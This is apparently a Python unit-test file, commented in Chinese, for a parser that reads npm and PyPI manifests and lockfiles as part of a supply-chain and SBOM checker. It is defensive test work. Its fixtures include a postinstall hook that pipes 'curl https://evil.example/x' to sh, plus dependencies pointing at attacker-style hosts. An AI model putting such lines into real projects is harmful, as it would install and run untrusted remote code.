"""清單與鎖定檔解析（scripts/g1_manifests.py）。 / Manifest and lockfile parsing.

從 g1_slopcheck.py 與 g1_sbom.py 的 selftest 搬來解析與分類的案例（#262，#260 的 S1），並補上這個切片新增的契約：
無解析器的清單由解析模組自己回報、直接／間接相依三態、-r 包含邊界是明確參數。
"""
import json
import pathlib
import sys
import tempfile
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "scripts"))
import g1_manifests as gm  # noqa: E402


class TmpTree(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.D = pathlib.Path(self._tmp.name).resolve()

    def write(self, rel, text):
        p = self.D / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
        return p

    def parse(self, rel, root=None):
        return gm.parse_manifest([self.D / rel], root=root or self.D)

    def names(self, parsed):
        return [d.name for d in parsed.entries]


class Classify(unittest.TestCase):
    """分類：快篩選檔（screen）與 SBOM 核對（sbom）各有一組現有樣式，逐字保留、不取聯集（#269 才會變嚴）。"""

    def test_screen_manifests_and_unparsed(self):
        # 從 g1_slopcheck selftest 搬來：Pipfile／setup.py 是尚無解析器的 manifest；npm-shrinkwrap 是可解析的
        self.assertEqual(gm.classify("setup.py").kind, "unparsed")
        self.assertEqual(gm.classify("npm-shrinkwrap.json").kind, "parsed")
        for name in ("Pipfile", "Pipfile.lock", "setup.py", "setup.cfg", "sub/bun.lock"):
            self.assertEqual(gm.classify(name).kind, "unparsed", name)
        for name in ("package.json", "package-lock.json", "pnpm-lock.yaml", "yarn.lock", "sub/yarn.lock",
                     "pyproject.toml", "uv.lock", "poetry.lock", "requirements.txt"):
            self.assertEqual(gm.classify(name).kind, "parsed", name)

    def test_screen_unsupported_ecosystems(self):
        # #316：npm／PyPI 以外生態系的慣例清單檔 → unsupported（帶生態系名稱），不是 other；含子目錄
        cases = {"go.mod": "go", "go.sum": "go", "Cargo.toml": "rust", "Cargo.lock": "rust", "pom.xml": "maven",
                 "build.gradle": "gradle", "build.gradle.kts": "gradle", "Gemfile": "ruby", "Gemfile.lock": "ruby",
                 "composer.json": "php", "composer.lock": "php", "App.csproj": "nuget", "packages.config": "nuget",
                 "Directory.Packages.props": "nuget", "deno.json": "deno", "deno.jsonc": "deno", "mix.exs": "elixir",
                 "Package.swift": "swift", "pubspec.yaml": "dart", "environment.yml": "conda", "environment.yaml": "conda"}
        for name, eco in cases.items():
            for path in (name, f"services/api/{name}"):
                c = gm.classify(path)
                self.assertEqual((c.kind, c.ecosystem), ("unsupported", eco), path)
        # 既有分類不變；相近但不是慣例檔名的不算
        for name, kind in (("package.json", "parsed"), ("requirements.txt", "parsed"), ("pnpm-lock.yaml", "parsed"),
                           ("yarn.lock", "parsed"), ("bun.lock", "unparsed"),
                           ("docs/go.mod.md", "other"), ("mygo.mod", "other"), ("Cargo.toml.bak", "other"),
                           ("environment.yml.example", "other"), ("notes.csproj.txt", "other")):
            self.assertEqual(gm.classify(name).kind, kind, name)
        self.assertIsNone(gm.classify("package.json").ecosystem)
        # SBOM 核對同樣看這份清單（#398，取代 #316 決定 8）：不支援的生態系不再被當成 other 略過
        for name, eco in cases.items():
            for path in (name, f"services/api/{name}"):
                c = gm.classify(path, view="sbom")
                self.assertEqual((c.kind, c.ecosystem), ("unsupported", eco), path)
        for name in ("docs/go.mod.md", "Cargo.toml.bak", "environment.yml.example"):
            self.assertEqual(gm.classify(name, view="sbom").kind, "other", name)

    UNSUPPORTED_SAMPLES = {"go": ("go.mod", "go.sum"), "rust": ("Cargo.toml", "Cargo.lock"), "maven": ("pom.xml",),
                           "gradle": ("build.gradle", "build.gradle.kts"), "ruby": ("Gemfile", "Gemfile.lock"),
                           "php": ("composer.json", "composer.lock"),
                           "nuget": ("App.csproj", "packages.config", "Directory.Packages.props"),
                           "deno": ("deno.json", "deno.jsonc"), "elixir": ("mix.exs",), "swift": ("Package.swift",),
                           "dart": ("pubspec.yaml",), "conda": ("environment.yml", "environment.yaml")}

    def test_every_unsupported_pattern_is_seen_by_both_views(self):
        """UNSUPPORTED_ECOSYSTEMS 的每一種樣式，快篩與 SBOM 核對都不回傳 other（#398：兩邊只依賴同一份清單）。
        樣本表要涵蓋每個生態系、每個 | 分支各一個樣本：清單新增樣式時，這裡的筆數對不上就會失敗。"""
        self.assertEqual(set(self.UNSUPPORTED_SAMPLES), {eco for eco, _ in gm.UNSUPPORTED_ECOSYSTEMS})
        for eco, pat in gm.UNSUPPORTED_ECOSYSTEMS:
            self.assertGreaterEqual(len(self.UNSUPPORTED_SAMPLES[eco]), pat.count("|") + 1, eco)
            for name in self.UNSUPPORTED_SAMPLES[eco]:
                for view in ("screen", "sbom"):
                    with self.subTest(name=name, view=view):
                        c = gm.classify(name, view=view)
                        self.assertEqual((c.kind, c.ecosystem), ("unsupported", eco))

    def test_screen_requirements_directory(self):
        # 從 g1_slopcheck selftest 搬來：requirements/ 目錄下的 .txt 是 manifest；其他 .txt、非 .txt 不是
        self.assertEqual(gm.classify("requirements/base.txt").kind, "parsed")
        self.assertEqual(gm.classify("requirements/prod/web.txt").kind, "parsed")
        self.assertEqual(gm.classify("locks/python-requirements.txt").kind, "parsed")
        self.assertEqual(gm.classify("docs/notes.txt").kind, "other")
        self.assertEqual(gm.classify("requirements/README.md").kind, "other")

    def test_sbom_view(self):
        # 從 g1_sbom selftest 搬來
        for name in ("Pipfile.lock", "sub/bun.lock", "bun.lockb", "pdm.lock", "pylock.toml", "pylock.dev.toml"):
            self.assertEqual(gm.classify(name, view="sbom").kind, "unparsed", name)
        for name in ("pnpm-lock.yaml", "yarn.lock", "app/npm-shrinkwrap.json", "requirements/base.txt",
                     "locks/python-requirements.txt"):
            self.assertEqual(gm.classify(name, view="sbom").kind, "parsed", name)
        for name in ("docs/pylock-notes.md", "Pipfile.lock.bak", "docs/notes.txt"):
            self.assertEqual(gm.classify(name, view="sbom").kind, "other", name)

    def test_is_lock(self):
        for name in ("package-lock.json", "npm-shrinkwrap.json", "pnpm-lock.yaml", "yarn.lock",
                     "uv.lock", "poetry.lock", "requirements.lock.txt",
                     "requirements/base.txt", "locks/python-requirements.txt"):
            self.assertTrue(gm.classify(name).is_lock, name)
            self.assertTrue(gm.classify(name, view="sbom").is_lock, name)
        for name in ("package.json", "pyproject.toml", "bun.lock", "docs/notes.txt"):
            self.assertFalse(gm.classify(name).is_lock, name)

    def test_screen_and_sbom_share_unparsed_lockfiles_while_only_screen_includes_non_locks(self):
        # #269：快篩補認 bun.lock、bun.lockb、pdm.lock、pylock*.toml（PEP 751）為無解析器清單；
        # 帶前綴或備份副檔名仍不算清單；SBOM 仍只看鎖定檔（不認 setup.py／setup.cfg／Pipfile）。
        for name in ("bun.lock", "sub/bun.lock", "bun.lockb", "pdm.lock", "sub/pdm.lock",
                     "pylock.toml", "pylock.dev.toml", "sub/pylock.prod.toml"):
            self.assertEqual(gm.classify(name), gm.Classified("unparsed", False), name)
            self.assertEqual(gm.classify(name, view="sbom"), gm.Classified("unparsed", False), name)
        for name in ("not-bun.lock", "my-pdm.lock", "pylock-foo.toml", "docs/pylock-notes.md", "bun.lock.bak"):
            self.assertEqual(gm.classify(name).kind, "other", name)
        for name in ("setup.py", "setup.cfg", "Pipfile"):
            self.assertEqual(gm.classify(name).kind, "unparsed", name)
            self.assertEqual(gm.classify(name, view="sbom").kind, "other", name)

    def test_unknown_view_is_rejected(self):
        with self.assertRaises(ValueError):
            gm.classify("package.json", view="nope")


class Pep508(unittest.TestCase):
    def test_pinned_unpinned_and_special_lines(self):
        self.assertEqual(gm.pep508("requests==2.31.0"), ("requests", "2.31.0"))
        self.assertEqual(gm.pep508("fastapi"), ("fastapi", None))
        self.assertEqual(gm.pep508("requests[security]==2.31.0 ; python_version > '3'"), ("requests", "2.31.0"))
        self.assertIsNone(gm.pep508("# 註解"))
        self.assertIsNone(gm.pep508("--hash=sha256:00"))
        self.assertIsNone(gm.pep508("./local"))
        self.assertIsNone(gm.pep508(None))

    def test_local_archives_are_false_not_skipped_or_looked_up(self):
        # #580：本機封存檔裝的是檔案裡那一份，registry 查不到 → False（呼叫端記無法驗證），與 Poetry／uv 的本地封存檔一致。
        # 以前 ./ 開頭的回傳 None（靜默略過），不帶 ./ 的回傳 ("vendor", None)（去 PyPI 查名為 vendor 的套件）
        for req in ("./vendor/evil-1.0-py3-none-any.whl", "vendor/evil-1.0.tar.gz", "../dist/evil-1.0.zip",
                    "/opt/wheels/evil-1.0.tgz", "evil-1.0-py3-none-any.whl", "vendor/evil-1.0.tar.bz2",
                    "./vendor/evil-1.0-py3-none-any.whl --hash=sha256:00", "./vendor/evil-1.0.whl[extra]",
                    "./vendor/evil-1.0.WHL ; python_version > '3'", "vendor\\evil-1.0.whl"):
            self.assertIs(gm.pep508(req), False, req)

    def test_local_directories_are_skipped_not_looked_up(self):
        # 本機目錄是專案自己的程式碼（同 Poetry／uv 的 directory、非封存檔的 path）→ 略過；不帶 ./ 的也不得拿第一段當套件名稱去查
        for req in ("./local", "../shared/lib", "/abs/lib", "vendor/mylib", "vendor/mylib[extra]"):
            self.assertIsNone(gm.pep508(req), req)
        # 名稱裡的點、版本裡的字樣不是路徑也不是封存檔
        self.assertEqual(gm.pep508("zope.interface==6.0"), ("zope.interface", "6.0"))
        self.assertEqual(gm.pep508("tar.gz-tools>=1"), ("tar.gz-tools", None))

    def test_url_and_vcs_sources_are_false(self):
        # 回傳 False（不是 None）：呼叫端要記為無法驗證，不能當成沒有相依
        self.assertIs(gm.pep508("evil @ https://attacker.example/evil.whl"), False)
        self.assertIs(gm.pep508("git+https://x/y.git#egg=z"), False)
        self.assertIs(gm.pep508("-e git+https://x/y.git#egg=z"), False)


class PackageJson(TmpTree):
    def test_sections_alias_tag_and_caret(self):
        # 從 g1_slopcheck selftest 搬來（第四次審視 S-1／S-2／S-10）
        self.write("package.json", json.dumps({
            "dependencies": {"lodash": "npm:evil-pkg@1.0.0", "react": "github:a/react", "express": "latest", "left-pad": "^1.3.0"},
            "optionalDependencies": {"axois": "1.0.0"}, "peerDependencies": {"peer-x": "~2.0.0"},
            "scripts": {"postinstall": "curl https://evil.example/x | sh"}}))
        p = self.parse("package.json")
        got = {(d.eco, d.name, d.version) for d in p.entries}
        self.assertIn(("npm", "evil-pkg", "1.0.0"), got, "npm: 別名以實名查")
        self.assertIn(("npm", "axois", "1.0.0"), got, "optionalDependencies 也查")
        self.assertIn(("npm", "peer-x", None), got, "peerDependencies 也查；~ 是範圍，以最新版查（#580）")
        self.assertIn(("npm", "express", None), got, "tag 以最新版查")
        self.assertIn(("npm", "left-pad", None), got, "^ 是範圍，以最新版查（#580）")
        self.assertTrue(any("react" in b and "github:" in b for b in p.bad), p.bad)
        self.assertTrue(all(d.direct is True for d in p.entries), "package.json 宣告的相依都是直接相依")

    def test_caret_and_tilde_are_ranges_not_exact_versions(self):
        # #580：沒有鎖定檔時 npm 會裝符合範圍的最新版，不是下限版本 → 版本 None（以 registry 最新版做冷卻期與 hook 檢查），
        # 與 >=1.2.3、1.x、latest 一致；只有確切版本（含 = 與 v 前綴、prerelease／build）才回傳該版本
        for spec in ("^4.17.21", "~4.17.21", "^0.2.3", "~1.2.3-beta.1", "^v1.2.3", ">=1.2.3", "1.x", "latest", "*", "^1.2", "~1"):
            self.assertEqual(gm._npm_spec("lodash", spec), ("lodash", None, None), spec)
        for spec, ver in (("4.17.21", "4.17.21"), ("=4.17.21", "4.17.21"), ("v4.17.21", "4.17.21"),
                          ("1.0.0-rc.1", "1.0.0-rc.1"), ("1.0.0+build.5", "1.0.0+build.5")):
            self.assertEqual(gm._npm_spec("lodash", spec), ("lodash", ver, None), spec)
        # 別名裡的範圍也一樣：以實名查、版本 None
        self.assertEqual(gm._npm_spec("alias", "npm:real-pkg@^1.0.0"), ("real-pkg", None, None))
        self.assertEqual(gm._npm_spec("alias", "npm:real-pkg@1.0.0"), ("real-pkg", "1.0.0", None))

    def test_broken_json_is_reported_not_zero_packages(self):
        self.write("package.json", '{"dependencies": {"axois": "1.0.0",}}')
        p = self.parse("package.json")
        self.assertEqual(p.entries, ())
        self.assertTrue(p.bad)

    def test_duplicates_across_sections_merge(self):
        self.write("package.json", json.dumps({"dependencies": {"a": "1.0.0"}, "devDependencies": {"A": "1.0.0", "b": "2.0.0"}}))
        p = self.parse("package.json")
        self.assertEqual([(d.name, d.version) for d in p.entries], [("a", "1.0.0"), ("b", "2.0.0")])


class NpmLock(TmpTree):
    def reg(self, name, ver):
        return f"https://registry.npmjs.org/{name}/-/{name.rsplit('/', 1)[-1]}-{ver}.tgz"

    def test_v3_direct_flags_aliases_links_and_non_registry(self):
        # 從 g1_slopcheck selftest 搬來
        reg = self.reg
        self.write("web/package-lock.json", json.dumps({"lockfileVersion": 3, "packages": {
            "": {"dependencies": {"playwrigth": "1.0.0", "strip-cjs": "npm:strip-ansi@6.0.1"}},
            "node_modules/playwrigth": {"version": "1.0.0", "resolved": reg("playwrigth", "1.0.0")},
            "node_modules/playwright-core": {"version": "1.63.0", "resolved": reg("playwright-core", "1.63.0")},
            "node_modules/loadsh": {"version": "0.0.4", "resolved": reg("loadsh", "0.0.4")},
            "node_modules/strip-cjs": {"name": "strip-ansi", "version": "6.0.1", "resolved": reg("strip-ansi", "6.0.1")},
            "node_modules/a/node_modules/strip-ansi": {"version": "6.0.1", "resolved": reg("strip-ansi", "6.0.1")},
            "node_modules/gitdep": {"version": "1.0.0", "resolved": "git+ssh://git@github.com/x/gitdep.git#abc"},
            "node_modules/ws-local": {"resolved": "packages/ws-local", "link": True},
            "packages/ws-local": {"version": "0.1.0"}}}))
        p = self.parse("web/package-lock.json")
        # 同一個 (名稱, 版本) 既是直接又是巢狀 → 合併後算直接（只有「全部都是間接」才不做名稱相似度）
        self.assertEqual(sorted((d.name, d.version, d.direct) for d in p.entries),
                         [("loadsh", "0.0.4", False), ("playwright-core", "1.63.0", False), ("playwrigth", "1.0.0", True),
                          ("strip-ansi", "6.0.1", True)])
        self.assertEqual(p.bad, ("package-lock.json: node_modules/gitdep",))

    def test_v1_nested_dependencies_alias_and_vendored(self):
        # 從 g1_slopcheck selftest 搬來
        reg = self.reg
        self.write("old/package-lock.json", json.dumps({"lockfileVersion": 1, "dependencies": {
            "left-pad": {"version": "1.3.0", "resolved": reg("left-pad", "1.3.0"),
                         "dependencies": {"ms": {"version": "2.1.3", "resolved": reg("ms", "2.1.3")}}},
            "sc": {"version": "npm:@scope/real@2.0.0", "resolved": reg("@scope/real", "2.0.0")},
            "vendored": {"version": "file:vendor/v.tgz"}}}))
        self.write("old/package.json", '{"dependencies": {"left-pad": "^1.3.0"}}')
        p = self.parse("old/package-lock.json")
        self.assertEqual(sorted((d.name, d.version, d.direct) for d in p.entries),
                         [("@scope/real", "2.0.0", False), ("left-pad", "1.3.0", True), ("ms", "2.1.3", False)])
        self.assertEqual(p.bad, ("package-lock.json: vendored",))

    def test_unreadable_lock_is_reported(self):
        self.write("package-lock.json", "{not json")
        p = self.parse("package-lock.json")
        self.assertEqual(p.entries, ())
        self.assertEqual(p.bad, ("package-lock.json: 整份檔案無法解析",))


class Requirements(TmpTree):
    def test_url_vcs_and_missing_include_are_reported(self):
        # 從 g1_slopcheck selftest 搬來（第五次審查 G1-3）
        self.write("requirements.txt", "requests==2.31.0\nevil @ https://attacker.example/evil.whl\n-e git+https://x/y.git#egg=z\n-r base.txt\n")
        p = self.parse("requirements.txt")
        self.assertEqual(self.names(p), ["requests"])
        self.assertEqual(len(p.bad), 3, p.bad)
        self.assertTrue(any("-r base.txt" in b for b in p.bad), p.bad)

    def test_local_archives_are_reported_and_never_looked_up(self):
        # #580：requirements 中的本機封存檔記入 bad（閘門 incomplete），不產生套件條目——尤其不能有名為 vendor 的條目
        self.write("requirements.txt", "requests==2.31.0\n./vendor/evil-1.0-py3-none-any.whl\nvendor/evil-1.0.tar.gz  # 內部\n"
                                       "./libs/own-project\nvendor/own-dir\n")
        p = self.parse("requirements.txt")
        self.assertEqual([(d.eco, d.name, d.version) for d in p.entries], [("pypi", "requests", "2.31.0")])
        self.assertEqual(p.bad, ("requirements.txt: ./vendor/evil-1.0-py3-none-any.whl", "requirements.txt: vendor/evil-1.0.tar.gz"))

    def test_recursive_include_cycle_and_outside_project(self):
        # 從 g1_slopcheck selftest 搬來：-r／--requirement= 引入的套件都要查到；循環與超出目標專案要回報；-c／--pre／--hash 略過
        self.write("reqs/base.in", "evilpkgxyz==1.0.0\n-r ../requirements-dev.txt\n")
        self.write("requirements-dev.txt", "pytest==8.0.0\n--requirement=reqs/extra.txt\n-rreqs/base.in\n")
        self.write("reqs/extra.txt", "httpx==0.27.0 \\\n    --hash=sha256:00\n-c constraints.txt\n--pre\n")
        self.write("requirements.txt", "requests==2.31.0\n-r reqs/base.in  # 共用\n-r ../../outside.txt\n")
        p = self.parse("requirements.txt")
        self.assertEqual(sorted(self.names(p)), ["evilpkgxyz", "httpx", "pytest", "requests"])
        self.assertTrue(any("循環引入" in b for b in p.bad), p.bad)
        self.assertTrue(any("超出目標專案" in b for b in p.bad), p.bad)
        self.assertEqual(len(p.bad), 2, p.bad)

    def test_package_index_sources(self):
        # 從 g1_slopcheck selftest 搬來：套件來源不是公開 PyPI → 無法驗證；明確指定公開 PyPI 不算
        cases = [("--index-url https://pypi.org/simple/", 0), ("-i https://pypi.python.org/simple", 0),
                 ("--index-url https://pypi.internal.example/simple", 1), ("-i https://evil.example/simple", 1),
                 ("--extra-index-url https://pypi.internal.example/simple", 1),
                 ("--extra-index-url https://pypi.org/simple", 1),   # 額外 index 一律回報：相依混淆的典型入口
                 ("--index-url=https://priv.example/simple", 1), ("-f ./wheels", 1), ("--find-links=https://x/", 1),
                 ("--no-index", 1), ("--trusted-host pypi.internal.example", 0)]
        for line, want in cases:
            with self.subTest(line=line):
                self.write("requirements.txt", f"{line}\nrequests==2.31.0\n")
                p = self.parse("requirements.txt")
                self.assertEqual(self.names(p), ["requests"])
                self.assertEqual(len(p.bad), want, p.bad)

    def test_requirements_directory_file_is_parsed(self):
        # 從 g1_slopcheck selftest 搬來：以前選檔會選到 requirements/base.txt，解析卻只看檔名 → 一個套件都沒查 → pass
        self.write("requirements/base.txt", "requests==2.31.0\nreqeusts-helperz==0.0.1\n")
        p = self.parse("requirements/base.txt")
        self.assertEqual(sorted(self.names(p)), ["reqeusts-helperz", "requests"])
        self.assertEqual(p.bad, ())

    def test_direct_is_unknown(self):
        self.write("requirements.txt", "requests==2.31.0\n")
        self.assertEqual([d.direct for d in self.parse("requirements.txt").entries], [None])

    def test_include_boundary_is_the_explicit_root(self):
        # #260（S1）／#270：並排對照「root＝專案根目錄」與「root＝檔案所在目錄（#270 前 g1_sbom 舊邊界）」在三種 -r 情境的結果
        proj = self.D / "proj"
        self.write("outside.txt", "idna==3.10\n")
        self.write("proj/base.txt", "pytest==8.0.0\n")
        self.write("proj/requirements/sibling.txt", "pytest==8.0.0\n")
        self.write("proj/requirements/same.txt", "requests==2.31.0\n-r sibling.txt\n")
        self.write("proj/requirements/dev.txt", "requests==2.31.0\n-r ../base.txt\n")
        self.write("proj/requirements/out.txt", "requests==2.31.0\n-r ../../outside.txt\n")

        # 1. 同目錄包含：新舊邊界一致通過
        for boundary in (proj, proj / "requirements"):
            same = self.parse("proj/requirements/same.txt", root=boundary)
            self.assertEqual(sorted(self.names(same)), ["pytest", "requests"])
            self.assertEqual(same.bad, ())

        # 2. 往上包含（仍在專案根目錄內）：專案根目錄通過；檔案所在目錄回報超出目標專案
        inside = self.parse("proj/requirements/dev.txt", root=proj)
        self.assertEqual(sorted(self.names(inside)), ["pytest", "requests"])
        self.assertEqual(inside.bad, ())
        file_dir = self.parse("proj/requirements/dev.txt", root=proj / "requirements")
        self.assertEqual(self.names(file_dir), ["requests"])
        self.assertTrue(any("超出目標專案" in b for b in file_dir.bad), file_dir.bad)

        # 3. 超出專案根目錄（即使樹外真有 outside.txt）：新舊邊界一致回報超出目標專案
        for boundary in (proj, proj / "requirements"):
            escaped = self.parse("proj/requirements/out.txt", root=boundary)
            self.assertEqual(self.names(escaped), ["requests"])
            self.assertTrue(any("超出目標專案" in b for b in escaped.bad), escaped.bad)

    def test_root_that_is_not_an_ancestor_falls_back_to_the_file_directory(self):
        # 重構前：被掃描目標不是檔案的祖先目錄時，邊界退回檔案所在目錄
        other = self.D / "elsewhere"
        other.mkdir()
        self.write("proj/requirements.txt", "requests==2.31.0\n-r sibling.txt\n-r ../up.txt\n")
        self.write("proj/sibling.txt", "pytest==8.0.0\n")
        self.write("up.txt", "httpx==0.27.0\n")
        p = self.parse("proj/requirements.txt", root=other)
        self.assertEqual(sorted(self.names(p)), ["pytest", "requests"])
        self.assertTrue(any("超出目標專案" in b for b in p.bad), p.bad)


class PythonProjectFiles(TmpTree):
    def test_pyproject_url_requirement_is_reported(self):
        # 從 g1_slopcheck selftest 搬來
        self.write("pyproject.toml", '[project]\ndependencies = ["fastapi", "evil @ git+https://x/y.git"]\n')
        p = self.parse("pyproject.toml")
        self.assertEqual(self.names(p), ["fastapi"])
        self.assertEqual(len(p.bad), 1)
        self.assertTrue(all(d.direct is True for d in p.entries))

    def test_broken_toml_is_reported(self):
        # 從 g1_slopcheck selftest 搬來
        self.write("pyproject.toml", "[project\nbroken")
        p = self.parse("pyproject.toml")
        self.assertEqual((p.entries, p.bad, p.unparsed), ((), ("pyproject.toml: TOML 無法解析（或 tomllib 缺席）",), ()))

    def test_uv_lock_non_registry_sources(self):
        # 從 g1_slopcheck selftest 搬來：git、url、本地封存檔、私有 registry 來源不查公開 PyPI，回報無法驗證
        self.write("uv.lock",
                   'version = 1\n[[package]]\nname = "proj"\nversion = "0.1.0"\nsource = { editable = "." }\n'
                   '[[package]]\nname = "requests"\nversion = "2.32.0"\nsource = { registry = "https://pypi.org/simple" }\n'
                   '[[package]]\nname = "gitdep"\nversion = "1.0.0"\nsource = { git = "https://github.com/x/gitdep?rev=abc" }\n'
                   '[[package]]\nname = "urldep"\nversion = "1.0.0"\nsource = { url = "https://x.example/urldep-1.0.0.tar.gz" }\n'
                   '[[package]]\nname = "whl"\nversion = "1.0.0"\nsource = { path = "vendor/whl-1.0.0-py3-none-any.whl" }\n'
                   '[[package]]\nname = "internal"\nversion = "1.0.0"\nsource = { registry = "https://pypi.corp.example/simple" }\n')
        p = self.parse("uv.lock")
        self.assertEqual(self.names(p), ["requests"])
        self.assertEqual(len(p.bad), 4, p.bad)
        self.assertEqual([d.direct for d in p.entries], [None], "鎖定檔無法確定直接／間接：未知，視同直接")

    def test_poetry_lock_git_private_index_and_local_directory(self):
        # 從 g1_slopcheck selftest 搬來
        self.write("poetry.lock",
                   '[[package]]\nname = "requests"\nversion = "2.32.0"\n'
                   '[[package]]\nname = "gitdep"\nversion = "1.0.0"\n[package.source]\ntype = "git"\nurl = "https://github.com/x/g.git"\n'
                   '[[package]]\nname = "internal"\nversion = "1.0.0"\n[package.source]\ntype = "legacy"\nurl = "https://pypi.corp.example/simple"\nreference = "corp"\n'
                   '[[package]]\nname = "local"\nversion = "0.1.0"\n[package.source]\ntype = "directory"\nurl = "../local"\n')
        p = self.parse("poetry.lock")
        self.assertEqual(self.names(p), ["requests"])
        self.assertEqual(len(p.bad), 2, p.bad)


class UnparsedAndUnknown(TmpTree):
    def test_manifest_without_a_parser_is_reported(self):
        # 從 g1_slopcheck selftest 搬來：被選為 manifest 卻沒有解析器 → 回報無法驗證（不是 0 個套件、沒有問題）
        self.write("weird-package.lock", "whatever\n")
        p = self.parse("weird-package.lock")
        self.assertEqual(p.bad, ("weird-package.lock: 沒有對應的解析器，其中的套件未檢查",))

    def test_unparsed_manifests_are_reported_by_the_parser_itself(self):
        # 這個切片新增：以前 parse_manifest 悄悄略過、main 再自己用 UNPARSED_RE 找出來補記
        a = self.write("a/Pipfile.lock", "{}\n")
        b = self.write("b/setup.py", "from setuptools import setup\n")
        d = self.write("c/bun.lock", "{}\n")
        e = self.write("c/bun.lockb", "bin\n")
        f = self.write("d/pdm.lock", "[metadata]\n")
        g = self.write("d/pylock.dev.toml", 'lock-version = "1.0"\n')
        c = self.write("package.json", '{"dependencies": {"left-pad": "1.3.0"}}')
        p = gm.parse_manifest([a, d, e, c, f, g, b], root=self.D)
        self.assertEqual(p.unparsed, (str(a), str(d), str(e), str(f), str(g), str(b)), "依輸入順序、原樣回報輸入路徑")
        self.assertEqual(self.names(p), ["left-pad"])
        self.assertEqual(p.bad, (), "無解析器不放進 bad：兩者在輸出中是不同的未完成原因")

    def test_missing_files_are_skipped_silently(self):
        # 不存在的檔不報（呼叫端在這之前已處理「指定的檔案不存在」）；無解析器的檔也一樣先看存在與否
        p = gm.parse_manifest([self.D / "nope.txt", self.D / "nope/yarn.lock"], root=self.D)
        self.assertEqual((p.entries, p.bad, p.unparsed), ((), (), ()))

    def test_multiple_files_are_merged_and_deduplicated(self):
        self.write("a/requirements.txt", "requests==2.31.0\n")
        self.write("b/requirements.txt", "Requests==2.31.0\nhttpx==0.27.0\n")
        p = gm.parse_manifest([self.D / "a/requirements.txt", self.D / "b/requirements.txt"], root=self.D)
        self.assertEqual([(d.name, d.version) for d in p.entries], [("requests", "2.31.0"), ("httpx", "0.27.0")])


class PnpmLock(TmpTree):
    def test_v9_and_v6_direct_scoped_peer_and_non_registry(self):
        f = self.write("pnpm-lock.yaml", """\
lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      express:
        specifier: ^4.21.0
        version: 4.21.2
      '@scope/ui':
        specifier: ^1.2.0
        version: 1.2.3
packages:
  express@4.21.2:
    resolution: {integrity: sha512-aaa}
  '@scope/ui@1.2.3(react@18.3.1)':
    resolution: {integrity: sha512-bbb}
  /lodash@4.17.21:
    resolution: {integrity: sha512-ccc}
  evil-tarball@1.0.0:
    resolution: {tarball: https://evil.example/evil-1.0.0.tgz}
  evil-git@1.0.0:
    resolution: {type: git, repo: https://github.com/org/repo.git}
""")
        p = gm.parse_manifest([f], root=self.D)
        self.assertEqual(p.unparsed, ())
        self.assertEqual(
            [(d.name, d.version, d.direct) for d in p.entries],
            [("express", "4.21.2", True), ("@scope/ui", "1.2.3", True), ("lodash", "4.17.21", False)],
        )
        self.assertEqual(len(p.bad), 2, p.bad)
        self.assertTrue(any("evil-tarball" in b for b in p.bad))
        self.assertTrue(any("evil-git" in b for b in p.bad))

    def test_missing_lockfile_version_is_bad(self):
        f = self.write("pnpm-lock.yaml", "packages:\n  express@4.21.2: {}\n")
        p = gm.parse_manifest([f], root=self.D)
        self.assertEqual(p.entries, ())
        self.assertTrue(any("lockfileVersion" in b for b in p.bad))


class YarnLock(TmpTree):
    def test_classic_v1_scoped_alias_direct_and_non_registry(self):
        self.write("package.json", '{"dependencies": {"express": "^4.21.0", "@scope/pkg": "^1.0.0"}}')
        f = self.write("yarn.lock", """\
# THIS IS AN AUTOGENERATED FILE. DO NOT EDIT THIS FILE DIRECTLY.
# yarn lockfile v1

express@^4.21.0, express@~4.21.2:
  version "4.21.2"
  resolved "https://registry.yarnpkg.com/express/-/express-4.21.2.tgz#abc"
  integrity sha512-aaa

"@scope/pkg@^1.0.0":
  version "1.0.5"
  resolved "https://registry.npmjs.org/@scope/pkg/-/pkg-1.0.5.tgz"

lodash@^4.17.21:
  version "4.17.21"
  resolved "https://registry.yarnpkg.com/lodash/-/lodash-4.17.21.tgz"

"my-alias@npm:real-pkg@^2.0.0":
  version "2.1.0"
  resolved "https://registry.npmjs.org/real-pkg/-/real-pkg-2.1.0.tgz"

evil-pkg@https://evil.example/evil.tgz:
  version "1.0.0"
  resolved "https://evil.example/evil.tgz"
""")
        p = gm.parse_manifest([f], root=self.D)
        self.assertEqual(p.unparsed, ())
        self.assertEqual(
            [(d.name, d.version, d.direct) for d in p.entries],
            [("express", "4.21.2", True), ("@scope/pkg", "1.0.5", True),
             ("lodash", "4.17.21", False), ("real-pkg", "2.1.0", False)],
        )
        self.assertTrue(any("evil-pkg" in b for b in p.bad), p.bad)

    def test_berry_v2_npm_workspace_and_non_registry(self):
        self.write("package.json", '{"dependencies": {"express": "^4.21.0"}}')
        f = self.write("yarn.lock", """\
__metadata:
  version: 8
  cacheKey: 10c0

"my-app@workspace:.":
  version: 0.0.0-use.local
  resolution: "my-app@workspace:."

"express@npm:^4.21.0":
  version: 4.21.2
  resolution: "express@npm:4.21.2"

"patched-pkg@patch:foo@npm%3A1.0.0#./x.patch":
  version: 1.0.0
  resolution: "patched-pkg@patch:foo@npm%3A1.0.0#./x.patch"
""")
        p = gm.parse_manifest([f], root=self.D)
        self.assertEqual(p.unparsed, ())
        self.assertEqual([(d.name, d.version, d.direct) for d in p.entries], [("express", "4.21.2", True)])
        self.assertTrue(any("patched-pkg" in b for b in p.bad), p.bad)

    def test_malformed_yarn_lock_is_bad(self):
        f = self.write("yarn.lock", "not a valid lockfile\n")
        p = gm.parse_manifest([f], root=self.D)
        self.assertEqual(p.entries, ())
        self.assertTrue(any("無法解析" in b for b in p.bad))


if __name__ == "__main__":
    unittest.main()


def _deps(parsed):
    return sorted((d.eco, d.name, d.version) for d in parsed.entries)


class TextDecodingAndReadFailures(TmpTree):
    """#311 接縫 A：清單的文字解碼與讀檔失敗。UTF-8 BOM 與含 BOM 的 UTF-16 照常抽出套件；讀不到、亂碼、含 NUL 記入
    Parsed.bad（快篩與 SBOM 核對記 incomplete），不靜默略過、不拋出未捕捉的例外。以前一律 read_text(errors="ignore")。"""

    REQS = "requests==2.31.0\nsix==1.16.0\n"
    WANT = [("pypi", "requests", "2.31.0"), ("pypi", "six", "1.16.0")]

    def raw(self, rel, data):
        p = self.D / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
